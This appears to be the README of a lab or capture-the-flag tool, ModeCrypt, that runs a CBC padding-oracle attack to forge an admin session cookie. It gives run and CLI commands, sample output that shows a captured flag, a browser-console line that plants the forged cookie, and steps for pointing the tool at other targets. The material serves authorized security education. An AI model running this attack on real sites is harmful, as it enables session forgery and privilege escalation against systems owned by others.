# ModeCrypt — CBC Tool: Start Here

This file explains how to run the CBC padding-oracle demo from a fresh clone.
You do **not** need to read the source code to use it.

---

## 1. What this tool does

The target website stores your login in an encrypted cookie (`vault_session`).
The cookie uses **AES-CBC** without authentication, and the site reveals whether
the cookie's padding is valid. That leak is called a **padding oracle**.

ModeCrypt uses that leak to:

1. prove the oracle exists, and
2. encrypt an arbitrary payload (`{"admin":1}`) without knowing the secret key.

If it works, the site treats the forged cookie as an admin session.

---

## 2. What you need

- Python **3.10 or newer**
- A terminal (Terminal on macOS, PowerShell on Windows)
- Network access to the authorized target
- **No `pip install` is required** — the CBC tool only uses the Python standard
  library

Check your Python version:

```bash
python3 --version
```

---

## 3. Run it

Open a terminal and go to the `ModeCrypt` folder (the folder that contains
`run_cbc.sh`):

```bash
cd ModeCrypt
```

Run the whole demo with one command:

```bash
./run_cbc.sh
```

If you get `permission denied`, make it executable once:

```bash
chmod +x run_cbc.sh
./run_cbc.sh
```

The forge step sends a few thousand requests, so it normally takes **2–5
minutes**. Let it finish.

---

## 4. What a successful run looks like

Stage 1 — the tool checks for the oracle:

```text
== Step 1: is there a padding oracle? ==
Website    http://173.230.128.67:30707
Item       Session token
Mode       CBC
Objective  Detect distinguishable padding errors
Probes     12
Verdict    PADDING_ORACLE
Evidence   valid sample accepted 3/3 times
Evidence   malformed samples accepted 0/9 times
Evidence   rejected responses were uniform
```

Stage 2 — the tool forges the admin cookie and verifies it:

```text
== Step 2: forge the admin token and verify it ==
Website    http://173.230.128.67:30707
Item       Session token
Mode       CBC
Objective  Regular user performs the admin-only vault action
Payload    {"admin":1}
Workers    16
Probes     3162
Oracle     HTTP 200
Forged     d2cd3adf...3626
Verify     HTTP 200
Evidence   forged 32-byte token from a 11-byte payload
Evidence   oracle endpoint returned HTTP 200
Evidence   oracle response: {"flag":"flag{...}","status":"ok"}
Evidence   verify URL returned HTTP 200
Evidence   verify marker found
Result     SUCCESS
```

The forged token is **different every run** (a random IV is used each time), but
all valid forged tokens produce the same result.

---

## 5. What the lines mean

| Line | Meaning |
|---|---|
| `Website` | The target that was tested |
| `Item` | The encrypted thing being attacked (`vault_session`) |
| `Mode` | Encryption mode: CBC |
| `Objective` | What the tool is trying to prove |
| `Probes` | How many HTTP requests were sent |
| `Verdict` | `PADDING_ORACLE` means the site leaks padding validity |
| `Payload` | The plaintext we made the site accept |
| `Oracle` | `/check` response: `200` = admin, `403` = valid but not admin, `400` = bad padding |
| `Forged` | The cookie value that achieves the objective |
| `Verify` | The `/dashboard` response code |
| `Result` | `SUCCESS`, `FAILED`, or `UNVERIFIED` |

`SUCCESS` means: the forged cookie was accepted and the admin-only page loaded.

---

## 6. See the result in a browser

The forged token is printed after `Forged`. You can also find it in the report
file. Use it like this:

1. Open `http://173.230.128.67:30707` in Chrome, Edge, or Firefox.
2. Press **F12** to open developer tools.
3. Open the **Console** tab.
4. Paste the line below, replacing the token with your `Forged` value:

```js
document.cookie = "vault_session=PASTE_FORGED_TOKEN_HERE; path=/"; location.href = "/dashboard";
```

5. Press Enter. The dashboard should show `Admin: True` and the admin vault.

To undo it, click **Logout** on the dashboard, or delete the `vault_session`
cookie in **DevTools → Application → Cookies**.

---

## 7. The report file

Every run writes `cbc-attack-report.json`. It contains:

```json
{
  "website": "http://173.230.128.67:30707",
  "item": "Session token",
  "mode": "CBC",
  "objective": "Regular user performs the admin-only vault action",
  "payload": "{\"admin\":1}",
  "forged_token": "...",
  "observed_evidence": ["...", "..."],
  "outcome": "SUCCESS"
}
```

View it with:

```bash
cat cbc-attack-report.json
```

This file is the evidence you attach to a report or demo.

---

## 8. Run only one stage

```bash
./run_cbc.sh probe    # oracle check only, about 10 seconds
./run_cbc.sh forge    # forge and verify only
./run_cbc.sh          # both (default)
```

You can also call the CLI directly:

```bash
# Probe (the script already knows a valid sample token for this lab)
PYTHONPATH=src python3 -m modecrypt.main cbc probe oracle.json \
  --token "PASTE_A_VALID_TOKEN_HERE" --token-encoding hex --authorized

PYTHONPATH=src python3 -m modecrypt.main cbc forge oracle.json \
  --payload '{"admin":1}' \
  --verify-url http://173.230.128.67:30707/dashboard \
  --cookie-name vault_session \
  --verify-marker "Admin Vault" \
  --report cbc-attack-report.json \
  --authorized
```

---

## 9. The important files

| File | Purpose |
|---|---|
| `run_cbc.sh` | One-command demo. Edit the variables at the top to change target or payload. |
| `oracle.json` | Tells the tool how to talk to the site: URL, JSON field, hex encoding, accepted HTTP codes. |
| `cbc-attack-report.json` | Generated result: evidence and outcome. |
| `src/modecrypt/` | The tool's source code. You do not need to edit it to run the demo. |
| `tests/` | Offline tests. They never contact the website. |

`oracle.json` already points at the lab target. It looks like this:

```json
{
  "url": "http://173.230.128.67:30707/check",
  "method": "POST",
  "token_location": "json",
  "token_name": "cookie",
  "token_encoding": "hex",
  "accepted_status": [200, 403]
}
```

---

## 10. Use a different target

Edit the top of `run_cbc.sh`:

```bash
TARGET="http://your-target"
ORACLE_FILE="oracle.json"
PAYLOAD='{"admin":1}'
COOKIE_NAME="vault_session"
VERIFY_URL="$TARGET/dashboard"
VERIFY_MARKER="Admin Vault"
```

You will also need to change `oracle.json` to match that site's endpoint, field
name, encoding, and response codes. Only test systems you own or have explicit
written permission to assess.

---

## 11. Run the tests

These run offline and never contact the target:

```bash
PYTHONPATH=src python3 -m unittest discover -s tests -v
```

Expected: all tests pass.

---

## 12. Troubleshooting

| Problem | Fix |
|---|---|
| `permission denied` | `chmod +x run_cbc.sh` |
| `Connection refused` / timeout | The target is offline or the IP changed. |
| `command not found: python3` | Install Python 3.10+ or try `python`. |
| `No module named modecrypt` | Run from the `ModeCrypt` folder; `run_cbc.sh` sets `PYTHONPATH` for you. |
| `Verdict NO_ORACLE` | The site does not leak padding errors. Stop — the attack does not apply. |
| Takes a long time | Normal. Forging sends thousands of requests. |
| `Result UNVERIFIED` | The token was forged but admin access could not be confirmed. Check `--verify-url` and `--verify-marker`. |

---

## 13. Authorized use only

This tool is for education and authorized security testing. Only run it against
systems you own or have explicit written permission to test. The remote oracle
adapter refuses to run unless `--authorized` is passed, and `run_cbc.sh` passes
it for the approved lab target only.
